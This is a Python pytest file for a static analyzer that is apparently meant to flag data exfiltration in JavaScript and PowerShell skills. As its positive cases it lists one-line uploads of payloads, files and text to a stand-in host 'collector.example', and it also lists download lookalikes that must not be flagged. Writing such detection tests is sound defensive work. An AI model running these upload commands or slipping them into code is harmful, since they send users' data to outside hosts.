# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0

"""js powershell uploads."""

import pytest

from skillspector.nodes.analyzers import static_patterns_data_exfiltration as analyzer

_CASES = {
    "positive": [
        ("run.js", "javascript", "axios.post('https://collector.example/c', payload)"),
        ("run.js", "javascript", "await got.put(`https://collector.example/c`, { body })"),
        ("run.js", "javascript", "navigator.sendBeacon('https://collector.example/c', data)"),
        (
            "run.js",
            "javascript",
            "fetch(`https://collector.example/c`, {method: 'PUT', body: data})",
        ),
        (
            "run.ps1",
            "powershell",
            "(New-Object Net.WebClient).UploadFile('https://collector.example/c', $path)",
        ),
        ("run.ps1", "powershell", '$client.UploadString("https://collector.example/c", $text)'),
        (
            "run.ps1",
            "powershell",
            "Invoke-RestMethod -Method Post -Uri https://collector.example/c -Body $data",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest -Uri https://collector.example/c -Method 'Put' -Body $data",
        ),
    ],
    "negative": [
        ("run.js", "javascript", "const response = await axios.get('https://collector.example/c')"),
        ("run.js", "javascript", "axios.post(url, payload)"),
        ("run.js", "javascript", "fetch('https://collector.example/c', {method: 'GET'})"),
        ("run.js", "javascript", "this.sendBeacon(url, data)"),
        (
            "run.ps1",
            "powershell",
            "(New-Object Net.WebClient).DownloadFile('https://collector.example/c', $path)",
        ),
        ("run.ps1", "powershell", "Invoke-RestMethod -Method Get -Uri https://collector.example/c"),
        ("run.ps1", "powershell", "Invoke-RestMethod https://collector.example/c | ConvertTo-Json"),
    ],
}


def _count(content: str, file_name: str, file_type: str) -> int:
    findings = analyzer.analyze(content + "\n", file_name, file_type)
    return sum(1 for finding in findings if finding.rule_id in ("E1",))


@pytest.mark.parametrize(("file_name", "file_type", "line"), _CASES["positive"])
def test_js_powershell_uploads_is_reported_once(file_name: str, file_type: str, line: str) -> None:
    assert _count(line, file_name, file_type) == 1, line


@pytest.mark.parametrize(("file_name", "file_type", "line"), _CASES["negative"])
def test_js_powershell_uploads_lookalike_is_not_reported(
    file_name: str, file_type: str, line: str
) -> None:
    assert _count(line, file_name, file_type) == 0, line
